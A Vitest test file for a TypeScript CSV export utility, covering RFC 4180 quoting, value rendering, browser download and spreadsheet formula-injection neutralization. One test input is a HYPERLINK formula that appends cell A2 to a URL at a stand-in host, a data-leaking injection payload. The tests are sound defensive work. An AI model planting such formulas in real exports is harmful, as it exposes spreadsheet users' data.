import { describe, it, expect, vi, afterEach } from "vitest";
import { toCsv, downloadCsv } from "./csvExport";

const columns = [
  { key: "name", header: "Name" },
  { key: "note", header: "Note" },
];

/** Split on the RFC 4180 record separator so row assertions stay readable. */
const lines = (csv: string): string[] => csv.split("\r\n");

describe("toCsv", () => {
  it("given no rows > emits the header row only", () => {
    expect(toCsv([], columns)).toBe("Name,Note");
  });

  it("given plain values > leaves them unquoted", () => {
    const csv = toCsv([{ name: "Ada", note: "fine" }], columns);
    expect(lines(csv)).toEqual(["Name,Note", "Ada,fine"]);
  });

  it("given a field containing a comma > wraps it in double quotes", () => {
    const csv = toCsv([{ name: "Lovelace, Ada", note: "ok" }], columns);
    expect(lines(csv)[1]).toBe('"Lovelace, Ada",ok');
  });

  it("given a field containing a double quote > doubles it and wraps the field", () => {
    const csv = toCsv([{ name: 'Ada "The Analyst"', note: "ok" }], columns);
    expect(lines(csv)[1]).toBe('"Ada ""The Analyst""",ok');
  });

  it("given a field containing a newline > wraps it so the record survives a round trip", () => {
    const csv = toCsv([{ name: "line1\nline2", note: "ok" }], columns);
    expect(csv).toBe('Name,Note\r\n"line1\nline2",ok');
  });

  it("given a field containing a carriage return > wraps it", () => {
    const csv = toCsv([{ name: "line1\r\nline2", note: "ok" }], columns);
    expect(csv).toBe('Name,Note\r\n"line1\r\nline2",ok');
  });

  it("given a comma and a quote in one field > quotes once and escapes the quote", () => {
    const csv = toCsv([{ name: 'a,b"c', note: "ok" }], columns);
    expect(lines(csv)[1]).toBe('"a,b""c",ok');
  });

  it("given null or undefined > renders an empty field", () => {
    const csv = toCsv([{ name: null, note: undefined }], columns);
    expect(lines(csv)[1]).toBe(",");
  });

  it("given a key absent from the row > renders an empty field", () => {
    const csv = toCsv([{ name: "Ada" }], columns);
    expect(lines(csv)[1]).toBe("Ada,");
  });

  it("given numbers > renders them via String()", () => {
    const csv = toCsv([{ name: 42, note: 0 }], columns);
    expect(lines(csv)[1]).toBe("42,0");
  });

  it("given a boolean > renders it via String()", () => {
    const csv = toCsv([{ name: true, note: false }], columns);
    expect(lines(csv)[1]).toBe("true,false");
  });

  it("given a Date > renders it as an ISO 8601 string", () => {
    const csv = toCsv(
      [{ name: new Date("2026-08-15T10:30:00.000Z"), note: "ok" }],
      columns,
    );
    expect(lines(csv)[1]).toBe("2026-08-15T10:30:00.000Z,ok");
  });

  it("given a header containing a comma or quote > escapes it the same way", () => {
    const csv = toCsv([], [{ key: "a", header: 'Total, "net"' }]);
    expect(csv).toBe('"Total, ""net"""');
  });

  it("given several rows > joins records with CRLF", () => {
    const csv = toCsv(
      [
        { name: "a", note: "1" },
        { name: "b", note: "2" },
      ],
      columns,
    );
    expect(csv).toBe("Name,Note\r\na,1\r\nb,2");
  });

  it("given no columns > emits an empty header and empty records", () => {
    expect(toCsv([{ name: "a" }], [])).toBe("\r\n");
  });
});

/*
 * Spreadsheet apps evaluate a cell that begins with =, +, -, @, tab or CR as a
 * formula. Exports carry text people typed (display names, notes), so such a
 * cell must open as plain text.
 */
describe("toCsv formula neutralization", () => {
  it.each([
    ["=SUM(A1:A2)", "'=SUM(A1:A2)"],
    ["+1+1", "'+1+1"],
    ["-2+3", "'-2+3"],
    ["@SUM(1)", "'@SUM(1)"],
  ])(
    "given a cell starting with a formula trigger (%s) > prefixes a single quote",
    (raw, expected) => {
      expect(lines(toCsv([{ name: raw, note: "ok" }], columns))[1]).toBe(
        `${expected},ok`,
      );
    },
  );

  it("given a leading tab > prefixes a single quote", () => {
    expect(lines(toCsv([{ name: "\tcmd", note: "ok" }], columns))[1]).toBe(
      "'\tcmd,ok",
    );
  });

  it("given a leading carriage return > prefixes a quote and still RFC 4180-quotes the field", () => {
    expect(toCsv([{ name: "\r=1", note: "ok" }], columns)).toBe(
      'Name,Note\r\n"\'\r=1",ok',
    );
  });

  it("given a formula that also needs quoting > neutralizes then quotes and escapes once", () => {
    const csv = toCsv(
      [{ name: '=HYPERLINK("https://x.test/?"&A2,"open")', note: "ok" }],
      columns,
    );
    expect(lines(csv)[1]).toBe(
      '"\'=HYPERLINK(""https://x.test/?""&A2,""open"")",ok',
    );
  });

  it("given plain signed numbers > leaves them numeric", () => {
    const csv = toCsv(
      [
        { name: -12.5, note: "-3" },
        { name: "+4", note: "-0.25" },
      ],
      columns,
    );
    expect(lines(csv).slice(1)).toEqual(["-12.5,-3", "+4,-0.25"]);
  });

  it("given a trigger character after the first position > leaves the cell alone", () => {
    expect(lines(toCsv([{ name: "a=b", note: "x-y" }], columns))[1]).toBe(
      "a=b,x-y",
    );
  });
});

describe("downloadCsv", () => {
  afterEach(() => {
    vi.unstubAllGlobals();
    vi.restoreAllMocks();
  });

  it("given no document (SSR render) > is a no-op instead of throwing", () => {
    expect(typeof document).toBe("undefined");
    expect(() => downloadCsv("x.csv", "a,b")).not.toThrow();
  });

  it("given a document > builds a blob URL, clicks the anchor, then revokes the URL", () => {
    const anchor = { href: "", download: "", click: vi.fn() };
    vi.stubGlobal("document", { createElement: vi.fn(() => anchor) });
    const createObjectURL = vi
      .spyOn(URL, "createObjectURL")
      .mockReturnValue("blob:fake-url");
    const revokeObjectURL = vi
      .spyOn(URL, "revokeObjectURL")
      .mockImplementation(() => undefined);

    downloadCsv("credit-scores.csv", "Name\r\nAda");

    expect(createObjectURL).toHaveBeenCalledWith(expect.any(Blob));
    expect(anchor.href).toBe("blob:fake-url");
    expect(anchor.download).toBe("credit-scores.csv");
    expect(anchor.click).toHaveBeenCalledTimes(1);
    expect(revokeObjectURL).toHaveBeenCalledWith("blob:fake-url");
  });

  it("given a document > tags the blob as UTF-8 CSV", async () => {
    const anchor = { href: "", download: "", click: vi.fn() };
    vi.stubGlobal("document", { createElement: vi.fn(() => anchor) });
    let captured: Blob | undefined;
    vi.spyOn(URL, "createObjectURL").mockImplementation((blob) => {
      captured = blob as Blob;
      return "blob:fake-url";
    });
    vi.spyOn(URL, "revokeObjectURL").mockImplementation(() => undefined);

    downloadCsv("out.csv", "Name\r\nAda");

    expect(captured?.type).toBe("text/csv;charset=utf-8;");
    expect(await captured?.text()).toBe("Name\r\nAda");
  });
});
